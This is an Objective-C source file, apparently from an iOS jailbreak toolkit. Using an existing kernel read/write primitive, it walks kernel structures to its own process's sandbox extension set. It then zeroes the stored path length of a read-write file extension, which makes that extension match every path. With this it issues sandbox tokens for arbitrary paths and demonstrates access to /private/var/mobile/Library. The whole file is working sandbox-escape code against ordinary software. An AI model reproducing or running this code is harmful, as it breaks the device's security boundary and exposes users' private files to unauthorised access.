#import "sandbox_token.h"

#import <dirent.h>
#import <errno.h>
#import <fcntl.h>
#import <limits.h>
#import <mach/mach_time.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>

extern char *sandbox_extension_issue_file(const char *extension_class,
                                          const char *path, uint32_t flags);
extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

static const char *const kReadWriteClass = "com.apple.app-sandbox.read-write";

// Sandbox kext layout (com.apple.security.sandbox, iOS 27.0 - 27.2.1):
//   sandbox + 0x10            extension set
//   set + 8 * (0..8)          class buckets (djb2(class) % 9)
//   class node  {next, extension list, class name}
//   extension   +0x00 next, +0x36 type (0 = file), +0x40 path, +0x48 length
static const uint64_t kSandboxExtensionSetOffset = 0x10;
static const unsigned kExtensionBucketCount = 9;
static const uint64_t kClassNodeListOffset = 0x08;
static const uint64_t kExtensionTypeOffset = 0x36;
static const uint64_t kExtensionPathOffset = 0x40;
static const uint64_t kExtensionLengthOffset = 0x48;
static const unsigned kMaximumListLength = 4096;

static uint64_t ElapsedMilliseconds(uint64_t start) {
    mach_timebase_info_data_t timebase;
    mach_timebase_info(&timebase);
    return (uint64_t)((__uint128_t)(mach_absolute_time() - start) *
        timebase.numer / timebase.denom / 1000000ULL);
}

typedef struct {
    krw_log_block_t logger;
    NSString *failure;
    unsigned reads;
} SandboxWalk;

static void Log(SandboxWalk *walk, NSString *format, ...) NS_FORMAT_FUNCTION(2, 3);
static void Log(SandboxWalk *walk, NSString *format, ...) {
    va_list arguments;
    va_start(arguments, format);
    NSString *line = [[NSString alloc] initWithFormat:format
                                            arguments:arguments];
    va_end(arguments);
    if (walk->logger) walk->logger([@"[SBX] " stringByAppendingString:line]);
}

static BOOL Fail(SandboxWalk *walk, NSString *format, ...) NS_FORMAT_FUNCTION(2, 3);
static BOOL Fail(SandboxWalk *walk, NSString *format, ...) {
    va_list arguments;
    va_start(arguments, format);
    walk->failure = [[NSString alloc] initWithFormat:format
                                           arguments:arguments];
    va_end(arguments);
    Log(walk, @"FAIL %@", walk->failure);
    return NO;
}

// Use the CPU's address-width/tag configuration, not a fixed PAC bit mask.
static uint64_t Strip(uint64_t pointer) {
    register uint64_t address __asm__("x0") = pointer;
    __asm__(".long 0xdac147e0" : "+r"(address)); // XPACD X0, also in arm64 builds.
    return address;
}

static BOOL IsKernelPointer(uint64_t pointer) {
    uint64_t untagged = pointer | 0x0f00000000000000ULL;
    return untagged >= 0xfffffe0000000000ULL &&
        untagged < 0xfffffffffffff000ULL;
}

static BOOL Read(SandboxWalk *walk, uint64_t address, void *out, size_t size,
                 const char *what) {
    if (!IsKernelPointer(address)) {
        return Fail(walk, @"%s: 0x%llx is not a kernel address", what, address);
    }
    ++walk->reads;
    if (krw_kreadbuf(address, out, size) != KRWStatusOK) {
        return Fail(walk, @"%s: read 0x%llx failed: %@", what, address,
                    krw_last_error());
    }
    return YES;
}

static BOOL ReadPointer(SandboxWalk *walk, uint64_t address, uint64_t *out,
                        const char *what) {
    uint64_t raw = 0;
    if (!Read(walk, address, &raw, sizeof raw, what)) return NO;
    *out = Strip(raw);
    return YES;
}

// proc of this process, by walking allproc (newest first).
static BOOL FindSelfProc(SandboxWalk *walk, const KRWProcessLayout *layout,
                         uint64_t slide, uint64_t *procOut) {
    uint64_t proc = 0;
    if (!ReadPointer(walk, layout->allproc + slide, &proc, "allproc")) return NO;
    const int32_t self = getpid();
    for (unsigned i = 0; proc && i < kMaximumListLength; ++i) {
        int32_t pid = -1;
        if (!Read(walk, proc + layout->procPidOffset, &pid, sizeof pid,
                  "p_pid")) return NO;
        if (pid == self) {
            *procOut = proc;
            Log(walk, @"proc 0x%llx pid %d (entry %u of allproc)", proc, pid, i);
            return YES;
        }
        if (!ReadPointer(walk, proc, &proc, "p_list.le_next")) return NO;
    }
    return Fail(walk, @"pid %d is not on allproc", self);
}

// The consumed extension for `path`: a file extension whose stored path has
// exactly this length and these bytes.
static BOOL FindExtension(SandboxWalk *walk, uint64_t set, const char *path,
                          uint64_t *extensionOut) {
    const uint64_t wanted = strlen(path);
    for (unsigned bucket = 0; bucket < kExtensionBucketCount; ++bucket) {
        uint64_t node = 0;
        if (!ReadPointer(walk, set + 8 * bucket, &node, "class bucket")) {
            return NO;
        }
        for (unsigned n = 0; node && n < kMaximumListLength; ++n) {
            uint64_t extension = 0;
            if (!ReadPointer(walk, node + kClassNodeListOffset, &extension,
                             "class extensions")) return NO;
            for (unsigned e = 0; extension && e < kMaximumListLength; ++e) {
                uint64_t fields[2] = {0, 0};  // path pointer, length
                uint8_t type = 0xff;
                if (!Read(walk, extension + kExtensionTypeOffset, &type, 1,
                          "extension type") ||
                    !Read(walk, extension + kExtensionPathOffset, fields,
                          sizeof fields, "extension path")) return NO;
                if (type == 0 && fields[1] == wanted) {
                    char stored[PATH_MAX] = {0};
                    uint64_t storedPath = Strip(fields[0]);
                    if (wanted < sizeof stored &&
                        Read(walk, storedPath, stored, (size_t)wanted,
                             "extension path bytes") &&
                        !memcmp(stored, path, (size_t)wanted)) {
                        *extensionOut = extension;
                        Log(walk, @"extension 0x%llx bucket %u length %llu",
                            extension, bucket, wanted);
                        return YES;
                    }
                    if (walk->failure) return NO;
                }
                if (!ReadPointer(walk, extension, &extension,
                                 "extension next")) return NO;
            }
            if (!ReadPointer(walk, node, &node, "class next")) return NO;
        }
    }
    return Fail(walk, @"own container extension not found in the set");
}

// Clear the extension's path length with the zero carrier only.
//
// The unsigned-max carrier must not be used on this record: it treats
// target-0x1f0 as an object and reads fields of it, which lands in a
// neighbouring heap allocation with a different MTE tag and faults. The zero
// carrier touches exactly the eight target bytes. The original length is
// therefore never written back; releasing the extension handle afterwards
// makes the kernel unlink and free the whole record instead.
static BOOL ClearLength(SandboxWalk *walk, uint64_t extension) {
    const uint64_t address = extension + kExtensionLengthOffset;
    if (krw_kzero64(address) != KRWStatusOK) {
        return Fail(walk, @"length clear failed: %@", krw_last_error());
    }
    uint64_t check = ~0ULL;
    if (!Read(walk, address, &check, sizeof check, "length readback")) return NO;
    if (check != 0) {
        return Fail(walk, @"length readback 0x%llx after clear", check);
    }
    return YES;
}

NSDictionary<NSString *, NSString *> *krw_sandbox_issue_tokens(
    NSArray<NSString *> *paths, krw_log_block_t logger, NSString **failure) {
    SandboxWalk state = {.logger = logger};
    SandboxWalk *walk = &state;
    NSMutableDictionary<NSString *, NSString *> *tokens =
        [NSMutableDictionary dictionary];
    const uint64_t start = mach_absolute_time();

    KRWProcessLayout layout = {0};
    KRWInfo info = krw_info();
    if (!krw_is_ready() || !krw_process_layout(&layout)) {
        Fail(walk, @"kernel read/write or the process layout is unavailable");
        if (failure) *failure = walk->failure;
        return nil;
    }

    // 1. An ordinary extension for a directory this process already owns.
    char resolved[PATH_MAX];
    NSString *temporary = [NSTemporaryDirectory()
        stringByStandardizingPath];
    const char *own = realpath(temporary.fileSystemRepresentation, resolved);
    if (!own) own = temporary.fileSystemRepresentation;
    size_t ownLength = strlen(own);
    char ownPath[PATH_MAX];
    snprintf(ownPath, sizeof ownPath, "%s", own);
    while (ownLength > 1 && ownPath[ownLength - 1] == '/') {
        ownPath[--ownLength] = 0;
    }
    char *ownToken = sandbox_extension_issue_file(kReadWriteClass, ownPath, 0);
    int64_t handle = ownToken ? sandbox_extension_consume(ownToken) : -1;
    free(ownToken);
    if (handle < 0) {
        Fail(walk, @"could not consume an extension for %s (errno %d)",
             ownPath, errno);
        if (failure) *failure = walk->failure;
        return nil;
    }
    Log(walk, @"own extension consumed for %s (handle %lld)", ownPath, handle);

    // 2. Fast kernel I/O for the walk.
    BOOL openedSession = NO;
    if (info.bulkReadWindowSize != 0 &&
        krw_kread_bulk_session_begin() == KRWStatusOK) {
        openedSession = YES;
    }

    uint64_t proc = 0, ro = 0, backref = 0, cred = 0, label = 0, sandbox = 0;
    uint64_t set = 0, extension = 0;
    BOOL patched = NO;
    BOOL located =
        FindSelfProc(walk, &layout, info.kernelSlide, &proc) &&
        ReadPointer(walk, proc + layout.procROOffset, &ro, "p_proc_ro") &&
        ReadPointer(walk, ro, &backref, "proc_ro backref");
    if (located && (backref | 0x0f00000000000000ULL) !=
            (proc | 0x0f00000000000000ULL)) {
        located = Fail(walk, @"proc_ro backref 0x%llx != proc 0x%llx", backref,
                       proc);
    }
    located = located &&
        ReadPointer(walk, ro + layout.procROCredOffset, &cred, "p_ucred") &&
        ReadPointer(walk, cred + layout.credLabelOffset, &label, "cr_label") &&
        ReadPointer(walk, label + layout.labelSandboxOffset, &sandbox,
                    "sandbox slot") &&
        ReadPointer(walk, sandbox + kSandboxExtensionSetOffset, &set,
                    "extension set");
    if (located) {
        Log(walk, @"proc_ro 0x%llx ucred 0x%llx label 0x%llx sandbox 0x%llx set 0x%llx",
            ro, cred, label, sandbox, set);
        located = FindExtension(walk, set, ownPath, &extension);
    }

    // 3. Length zero: the extension becomes a prefix of every path.
    const BOOL dryRun = [NSProcessInfo.processInfo.arguments
        containsObject:@"--sbx-dry"];
    if (located && dryRun) {
        Log(walk, @"dry run: extension located, nothing written");
    }
    if (located && !dryRun && ClearLength(walk, extension)) {
        patched = YES;
        for (NSString *path in paths) {
            errno = 0;
            char *token = sandbox_extension_issue_file(
                kReadWriteClass, path.fileSystemRepresentation, 0);
            if (token) {
                tokens[path] = @(token);
                free(token);
                Log(walk, @"token issued for %@", path);
            } else {
                Log(walk, @"token for %@ refused (errno %d)", path, errno);
            }
        }
        // Non-destructive proof while the extension is wide open.
        DIR *directory = opendir("/private/var/mobile/Library");
        unsigned entries = 0;
        if (directory) {
            while (readdir(directory)) ++entries;
            closedir(directory);
        }
        Log(walk, @"/private/var/mobile/Library: %@",
            directory ? [NSString stringWithFormat:@"readable, %u entries",
                entries] : [NSString stringWithFormat:@"denied (errno %d)",
                errno]);
    }

    // 4. Releasing the handle frees the (now wide-open) record, so nothing
    //    of the patch outlives this call.
    if (openedSession) krw_kread_bulk_session_end();
    int released = sandbox_extension_release(handle);
    Log(walk, @"own extension released=%d patched=%d", released == 0, patched);

    Log(walk, @"%lu token(s), %u kernel reads, %llu ms",
        (unsigned long)tokens.count, walk->reads,
        ElapsedMilliseconds(start));
    if (failure) *failure = walk->failure;
    return tokens.count ? tokens : nil;
}
